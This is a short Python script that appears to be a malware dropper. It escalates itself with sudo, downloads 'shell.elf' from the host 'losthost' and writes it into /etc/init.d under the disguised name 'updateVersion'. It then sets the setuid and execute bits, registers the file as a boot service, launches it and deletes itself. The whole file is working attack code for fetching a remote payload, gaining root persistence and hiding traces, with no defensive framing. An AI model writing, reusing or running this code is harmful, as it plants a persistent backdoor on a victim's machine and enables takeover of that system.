import os
import sys
import requests

if os.geteuid() != 0:
    os.system("sudo python " + sys.argv[0])
    exit(0)

url = 'http://losthost/shell.elf'
r = requests.get(url, allow_redirects=True)
open('/etc/init.d/updateVersion', 'wb').write(r.content)


os.system('sudo chmod u+s /etc/init.d/updateVersion')
os.system('sudo chmod u+x /etc/init.d/updateVersion')
os.system('sudo update-rc.d updateVersion enable')
os.system('sudo /etc/init.d/updateVersion &')
os.remove(sys.argv[0])